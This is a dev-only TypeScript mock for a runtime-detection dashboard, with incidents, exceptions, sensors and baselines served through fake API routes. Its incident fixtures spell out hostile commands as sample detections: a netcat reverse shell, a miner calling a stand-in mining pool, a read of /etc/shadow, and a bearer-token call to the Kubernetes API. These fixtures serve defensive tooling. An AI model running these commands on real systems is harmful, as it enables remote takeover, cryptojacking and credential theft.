// DEV-ONLY fixtures and handlers for runtime detection (Security › Runtime,
// docs/design/runtime-security.md): incidents, their events and notes, and
// sensors with one gap. Commands are redacted as the agent sends them.
import type { RuntimeBaseline, RuntimeClusterSummary, RuntimeEvent, RuntimeException, RuntimeExceptionInput, RuntimeIncident, RuntimeNote, RuntimeSensor, SensorState } from '../api/types';
import * as db from './db';
import type { MockReq, MockRes } from './handlers';

type Handler = (req: MockReq, params: Record<string, string>) => MockRes | Promise<MockRes>;
const ok = (body: unknown, status = 200): MockRes => ({ status, body });
const notFound = (): MockRes => ({ status: 404, body: { error: 'not found' } });
const M = 60_000;
const H = 60 * M;
const ago = (ms: number) => new Date(Date.now() - ms).toISOString();

/** Clusters whose agent runs runtime detection. */
const ENABLED = ['eks-fra-data', 'oke-fra-erp', 'prod-aks-weu-01', 'onprem-factory-01'];
const clusterByName = (n: string) => db.clusters.find((c) => c.name === n);

type Incident = RuntimeIncident & { events: RuntimeEvent[]; notes: RuntimeNote[] };

function incident(
  clusterName: string,
  rule: string,
  severity: RuntimeIncident['severity'],
  ns: string,
  kind: string,
  name: string,
  cmd: string,
  parent: string,
  priority: string,
  opts: { events?: number; first?: number; last?: number; state?: RuntimeIncident['state']; pods?: string[] } = {},
): Incident | undefined {
  const c = clusterByName(clusterName);
  if (!c) return undefined;
  const pods = opts.pods ?? [`${name}-7d9c6-xk2lp`];
  const n = opts.events ?? 1;
  const last = opts.last ?? 30 * M;
  const first = opts.first ?? last;
  const events: RuntimeEvent[] = Array.from({ length: Math.min(n, 3) }, (_, i) => ({
    event_id: db.uuid().replace(/-/g, ''),
    time: ago(last + i * ((first - last) / Math.max(1, Math.min(n, 3) - 1 || 1))),
    priority,
    severity,
    node: `ip-10-2-${4 + i}-17`,
    pod: pods[i % pods.length],
    container: 'app',
    image_digest: 'sha256:5e0b8c1d4a7f2e9b3c6d8a1f4e7b2c5d9a3f6e8b1c4d7a2f5e9b3c6d8a1fa71c',
    process: { exe_path: cmd.split(' ')[0], name: cmd.split(' ')[0].split('/').pop(), pid: 4242 + i, ppid: 4200, user: 'etl', uid: 1001, redacted_cmdline: cmd },
    ancestors: [{ name: parent.split(' ')[0], redacted_cmdline: parent }, { name: 'sh' }, { name: 'containerd-shim' }],
    fields: { 'evt.type': 'execve' },
    tags: ['container', 'process', 'mitre_execution'],
    count: i === 0 ? 1 : Math.max(1, Math.floor(n / 3)),
  }));
  return {
    id: db.uuid(),
    cluster_id: c.id,
    cluster_name: c.name,
    rule,
    namespace: ns,
    workload_kind: kind,
    workload_name: name,
    severity,
    state: opts.state ?? 'open',
    first_seen_at: ago(first),
    last_seen_at: ago(last),
    event_count: n,
    last_command: cmd,
    acknowledged_at: opts.state === 'acknowledged' ? ago(last / 2) : undefined,
    acknowledged_by: opts.state === 'acknowledged' ? 'ayse@contoso.com' : undefined,
    events,
    notes: opts.state === 'acknowledged' ? [{ id: db.uuid(), author: 'ayse@contoso.com', body: 'Looking into it with the payments team.', created_at: ago(last / 2) }] : [],
  };
}

const incidents: Incident[] = [
  incident('eks-fra-data', 'Drop and execute new binary in container', 'critical', 'analytics', 'Deployment', 'etl-runner', '/tmp/.x/kworker --url stratum+tcp://pool.example:3333 --pass •••', 'bash /opt/etl/run.sh --since 1h', 'Critical', { events: 14, first: 58 * M, last: 30 * M, pods: ['etl-runner-7d9c6-xk2lp', 'etl-runner-7d9c6-m8qwz', 'etl-runner-7d9c6-p4rt9'] }),
  incident('oke-fra-erp', 'Redirect STDOUT/STDIN to Network Connection in Container', 'critical', 'shop', 'Deployment', 'storefront', 'sh -i', 'nc 10.20.3.4 4444 -e /bin/sh', 'Critical', { last: 73 * M }),
  incident('eks-fra-data', 'Outbound connection to mining pool port', 'high', 'analytics', 'Deployment', 'etl-runner', 'curl -s http://203.0.113.50:3333/', 'bash /opt/etl/run.sh --since 1h', 'Warning', { events: 6, first: 57 * M, last: 31 * M }),
  incident('prod-aks-weu-01', 'Read sensitive file untrusted', 'high', 'payments', 'Deployment', 'payments-api', 'cat /etc/shadow', 'sh -c cat /etc/shadow', 'Warning', { events: 2, first: 17 * H, last: 17 * H - M, state: 'acknowledged' }),
  incident('onprem-factory-01', 'Launch Package Management Process in Container', 'high', 'mes', 'DaemonSet', 'line-agent', 'apt-get install -y curl', 'sh -c apt-get install -y curl', 'Error', { last: 2 * H }),
  incident('prod-aks-weu-01', 'Terminal shell in container', 'medium', 'payments', 'StatefulSet', 'payments-pg', 'psql -h localhost -U app "password=•••"', 'bash', 'Notice', { events: 3, first: 23 * H, last: 22 * H, state: 'acknowledged' }),
  incident('onprem-factory-01', 'Contact K8S API Server From Container', 'medium', 'mes', 'CronJob', 'nightly-sync', 'curl -sk -H "Authorization: Bearer •••" https://10.96.0.1/api', 'sh -c /sync.sh', 'Notice', { events: 4, first: 8 * H, last: 8 * H - M }),
].filter((x): x is Incident => !!x);

const D = 24 * H;
const until = (ms: number) => new Date(Date.now() + ms).toISOString();
function exception(rule: string, sel: string, ns: string, kind: string, name: string, exe: string, reason: string, by: string, expires: string, hits: number, last: number | null): RuntimeException {
  return {
    id: db.uuid(), rule, cluster_selector: sel, namespace: ns, workload_kind: kind, workload_name: name, exe_path: exe, reason, expires_at: expires, hits,
    last_hit_at: last === null ? null : ago(last), created_by: by, created_at: ago(20 * D), updated_by: by, updated_at: ago(20 * D),
    expired: Date.parse(expires) < Date.now(),
  };
}
const exceptions: RuntimeException[] = [
  exception('Terminal shell in container', 'env=dev', '*', '*', '*', '', 'Developers debug in dev clusters with kubectl exec.', 'mehmet@contoso.com', until(61 * D), 312, 12 * M),
  exception('Launch Package Management Process in Container', 'all', 'ci-runners', 'Deployment', 'gitlab-runner', '/usr/bin/apt-get', 'CI jobs install build tools.', 'ayse@contoso.com', until(23 * D), 1904, 2 * M),
  exception('Contact K8S API Server From Container', 'olympos.io/cluster=oke-fra-erp', 'argocd', 'StatefulSet', 'argocd-application-controller', '', 'Argo CD talks to the API by design.', 'ayse@contoso.com', until(340 * D), 88210, 0),
  exception('Read sensitive file untrusted', 'all', 'backup', 'CronJob', 'legacy-tar', '', 'Old tar job reads /etc. Removed in Q3.', 'mehmet@contoso.com', ago(4 * D), 0, 12 * D),
];

function exceptionInvalid(b: Partial<RuntimeExceptionInput>): MockRes | undefined {
  const fields: Record<string, string> = {};
  if (!b.rule?.trim()) fields.rule = 'the Falco rule name, exactly';
  if (!b.reason?.trim()) fields.reason = 'say why this is expected';
  if (!b.expires_at) fields.expires_at = 'required: at most 365 days from now';
  else if (Date.parse(b.expires_at) - Date.now() > 365 * D) fields.expires_at = 'at most 365 days from now';
  return Object.keys(fields).length ? { status: 422, body: { error: 'invalid exception', fields } } : undefined;
}

/** A mock of the server's scope selector: "all", or comma-separated key=value pairs (the cluster name is olympos.io/cluster). */
function selects(sel: string, clusterId: string): boolean {
  if (sel === 'all') return true;
  const c = db.clusters.find((x) => x.id === clusterId);
  if (!c) return false;
  const labels: Record<string, string> = { ...c.labels, 'olympos.io/cluster': c.name };
  return sel.split(',').every((p) => {
    const [k, v] = p.split('=').map((t) => t.trim());
    return labels[k] === v;
  });
}

function coveredBy(x: RuntimeExceptionInput): Incident[] {
  const w = (p: string, v: string) => p === '*' || p === v;
  return incidents.filter(
    (i) => i.state !== 'resolved' && i.rule === x.rule && selects(x.cluster_selector, i.cluster_id) && w(x.namespace, i.namespace) && w(x.workload_kind, i.workload_kind) && w(x.workload_name, i.workload_name),
  );
}

function sensors(): RuntimeSensor[] {
  const out: RuntimeSensor[] = [];
  for (const name of ENABLED) {
    const c = clusterByName(name);
    if (!c) continue;
    const n = Math.min(c.nodes ?? 3, 6);
    for (let i = 1; i <= n; i++) {
      const gap = name === 'onprem-factory-01' && i > n - 2;
      const state: SensorState = gap ? 'kernel_too_old' : 'running';
      out.push({
        cluster_id: c.id,
        cluster_name: c.name,
        node: name === 'onprem-factory-01' ? `mes-line-0${i + 2}` : `${name}-node-${i}`,
        state,
        reason: gap ? 'kernel 4.19.0-26-amd64' : '',
        falco_version: '0.45.2',
        engine: gap ? '' : 'modern_bpf',
        rule_layers: gap
          ? []
          : [
              { file: 'falco_rules_yaml', sha256: '30a1a60263ab97650c851011468da03b17fc0096a7cfa3b6686eba5de73b865b' },
              { file: 'olympos_rules_yaml', sha256: '9eaa40a4a3de748579b70abcc53ee13d3386766916273f3c54b23224008e6e07' },
            ],
        kernel_version: gap ? '4.19.0-26-amd64' : '6.8.0-1021-azure',
        state_since: ago(gap ? 72 * H : 6 * 24 * H),
        updated_at: ago(M),
      });
    }
  }
  return out;
}

const inScope = (req: MockReq) => {
  const want = req.query.get('cluster');
  const c = want && want !== 'all' ? db.clusters.find((x) => x.id === want || x.name === want) : undefined;
  return (cid: string) => !want || want === 'all' || cid === c?.id;
};

const strip = ({ events: _e, notes: _n, ...i }: Incident): RuntimeIncident => i; // eslint-disable-line @typescript-eslint/no-unused-vars
const rank = { critical: 4, high: 3, medium: 2, low: 1 };

function act(id: string, f: (i: Incident) => MockRes | undefined): MockRes {
  const i = incidents.find((x) => x.id === id);
  if (!i) return notFound();
  if (!db.me().permissions.runtime_triage) return { status: 403, body: { error: 'your role does not allow this action' } };
  return f(i) ?? ok({ incident: strip(i) });
}

function note(i: Incident, body: unknown, required: boolean): MockRes | undefined {
  const text = typeof body === 'string' ? body.trim() : '';
  if (required && !text) return { status: 422, body: { error: 'a note is required', fields: { note: 'say what you found or did' } } };
  if (text.length > 4096) return { status: 422, body: { error: 'note too long', fields: { note: 'at most 4 KiB' } } };
  if (text) i.notes.push({ id: db.uuid(), author: db.me().principal.upn ?? 'you', body: text, created_at: new Date().toISOString() });
  return undefined;
}

/** Clusters with the process baseline on, and their workloads. */
const BASELINE: Record<string, 'learning' | 'active'> = { 'oke-fra-erp': 'active', 'prod-aks-weu-01': 'learning' };
function baselines(): RuntimeBaseline[] {
  const out: RuntimeBaseline[] = [];
  for (const [name, state] of Object.entries(BASELINE)) {
    const c = clusterByName(name);
    if (!c) continue;
    const ws: [string, string, string, number, number][] =
      state === 'active'
        ? [['erp', 'Deployment', 'invoice-worker', 14, 1], ['erp', 'Deployment', 'ledger-api', 9, 0], ['erp', 'CronJob', 'nightly-close', 6, 0]]
        : [['payments', 'Deployment', 'payments-api', 7, 0], ['payments', 'StatefulSet', 'payments-pg', 11, 0]];
    for (const [ns, kind, wname, pairs, detected] of ws) {
      out.push({
        cluster_id: c.id, cluster_name: c.name, namespace: ns, workload_kind: kind, workload_name: wname,
        image_digest: 'sha256:5e0b8c1d4a7f2e9b3c6d8a1f4e7b2c5d9a3f6e8b1c4d7a2f5e9b3c6d8a1fa71c',
        state, learn_until: state === 'active' ? ago(9 * D) : until(5 * D), started_at: state === 'active' ? ago(16 * D) : ago(2 * D),
        last_seen_at: ago(M), pairs, detected,
      });
    }
  }
  return out;
}

const canExcept = () => !!db.me().permissions.runtime_exceptions;
const exForbidden = (): MockRes => ({ status: 403, body: { error: 'your role does not allow this action' } });

export const runtimeRoutes: [string, string, Handler][] = [
  ['GET', '/security/runtime/baselines', (req) => ok({ baselines: baselines().filter((b) => inScope(req)(b.cluster_id)) })],
  ['GET', '/security/runtime/exceptions', () => ok({ exceptions: [...exceptions].sort((a, b) => Number(a.expired) - Number(b.expired)) })],
  [
    'POST',
    '/security/runtime/exceptions',
    (req) => {
      if (!canExcept()) return exForbidden();
      const b = req.body as RuntimeExceptionInput;
      const bad = exceptionInvalid(b);
      if (bad) return bad;
      const by = db.me().principal.upn;
      const x: RuntimeException = { ...b, expires_at: b.expires_at ?? '', id: db.uuid(), hits: 0, last_hit_at: null, created_by: by, created_at: new Date().toISOString(), updated_by: by, updated_at: new Date().toISOString(), expired: false };
      exceptions.push(x);
      return ok({ exception: x, covered_open: coveredBy(x).length }, 201);
    },
  ],
  [
    'GET',
    '/security/runtime/exceptions/:id',
    (_r, p) => {
      const x = exceptions.find((e) => e.id === p.id);
      return x ? ok({ exception: x, covered_open: coveredBy(x).length }) : notFound();
    },
  ],
  [
    'PUT',
    '/security/runtime/exceptions/:id',
    (req, p) => {
      if (!canExcept()) return exForbidden();
      const x = exceptions.find((e) => e.id === p.id);
      if (!x) return notFound();
      const bad = exceptionInvalid(req.body);
      if (bad) return bad;
      Object.assign(x, req.body, { updated_by: db.me().principal.upn, updated_at: new Date().toISOString() });
      return ok({ exception: x, covered_open: coveredBy(x).length });
    },
  ],
  [
    'DELETE',
    '/security/runtime/exceptions/:id',
    (_r, p) => {
      if (!canExcept()) return exForbidden();
      const n = exceptions.findIndex((e) => e.id === p.id);
      if (n < 0) return notFound();
      exceptions.splice(n, 1);
      return { status: 204 };
    },
  ],
  [
    'POST',
    '/security/runtime/exceptions/:id/resolve-covered',
    (_r, p) => {
      const x = exceptions.find((e) => e.id === p.id);
      if (!x) return notFound();
      const cov = coveredBy(x);
      for (const i of cov) {
        Object.assign(i, { state: 'resolved', resolution: 'manual', resolved_at: new Date().toISOString(), resolved_by: db.me().principal.upn });
        i.notes.push({ id: db.uuid(), author: db.me().principal.upn, body: `Covered by the runtime exception: ${x.reason}`, created_at: new Date().toISOString() });
      }
      return ok({ resolved: cov.length });
    },
  ],
  [
    'GET',
    '/security/runtime/incidents',
    (req) => {
      const want = inScope(req);
      const st = req.query.get('state') || 'active';
      const list = incidents
        .filter((i) => want(i.cluster_id))
        .filter((i) => (st === 'active' ? i.state !== 'resolved' : st === 'all' ? true : i.state === st))
        .sort((a, b) => rank[b.severity] - rank[a.severity] || b.last_seen_at.localeCompare(a.last_seen_at));
      return ok({ incidents: list.map(strip) });
    },
  ],
  [
    'GET',
    '/security/runtime/incidents/:id',
    (_req, p) => {
      const i = incidents.find((x) => x.id === p.id);
      return i ? ok({ incident: strip(i), events: i.events, notes: i.notes, can_operate: !!db.me().permissions.runtime_triage }) : notFound();
    },
  ],
  [
    'POST',
    '/security/runtime/incidents/:id/acknowledge',
    (req, p) =>
      act(p.id, (i) => {
        if (i.state !== 'open') return { status: 409, body: { error: `only an open incident can be acknowledged (it is ${i.state})` } };
        const bad = note(i, req.body?.note, false);
        if (bad) return bad;
        Object.assign(i, { state: 'acknowledged', acknowledged_at: new Date().toISOString(), acknowledged_by: db.me().principal.upn });
        return undefined;
      }),
  ],
  [
    'POST',
    '/security/runtime/incidents/:id/resolve',
    (req, p) =>
      act(p.id, (i) => {
        if (i.state === 'resolved') return { status: 409, body: { error: 'the incident is already resolved' } };
        const bad = note(i, req.body?.note, true);
        if (bad) return bad;
        Object.assign(i, { state: 'resolved', resolution: 'manual', resolved_at: new Date().toISOString(), resolved_by: db.me().principal.upn });
        return undefined;
      }),
  ],
  ['POST', '/security/runtime/incidents/:id/notes', (req, p) => act(p.id, (i) => note(i, req.body?.note, true))],
  ['GET', '/security/runtime/sensors', (req) => ok({ sensors: sensors().filter((s) => inScope(req)(s.cluster_id)).sort((a, b) => Number(a.state === 'running') - Number(b.state === 'running')) })],
  [
    'GET',
    '/security/runtime/clusters',
    (req) => {
      const want = inScope(req);
      const all = sensors();
      const rows: RuntimeClusterSummary[] = db.clusters
        .filter((c) => c.status !== 'pending' && c.status !== 'revoked' && want(c.id))
        .map((c) => {
          const s = all.filter((x) => x.cluster_id === c.id);
          const act = incidents.filter((i) => i.cluster_id === c.id && i.state !== 'resolved');
          const enabled = ENABLED.includes(c.name);
          return {
            cluster_id: c.id,
            cluster_name: c.name,
            enabled,
            sensors: s.length,
            sensors_running: s.filter((x) => x.state === 'running').length,
            active_incidents: act.length,
            active_critical: act.filter((i) => i.severity === 'critical').length,
            sent_24h: enabled ? 120 + s.length * 37 : 0,
            collapsed_24h: enabled ? 400 + s.length * 91 : 0,
            dropped_24h: c.name === 'eks-fra-data' ? 37 : 0,
            unmatched_24h: 0,
            dropped_by_rule_24h: (c.name === 'eks-fra-data' ? { 'Contact K8S API Server From Container': 37 } : {}) as Record<string, number>,
            baseline: enabled && !!BASELINE[c.name],
            baseline_learn_days: 7,
            baseline_learning: BASELINE[c.name] === 'learning' ? 2 : 0,
            baseline_active: BASELINE[c.name] === 'active' ? 3 : 0,
          };
        });
      return ok({ clusters: rows });
    },
  ],
];
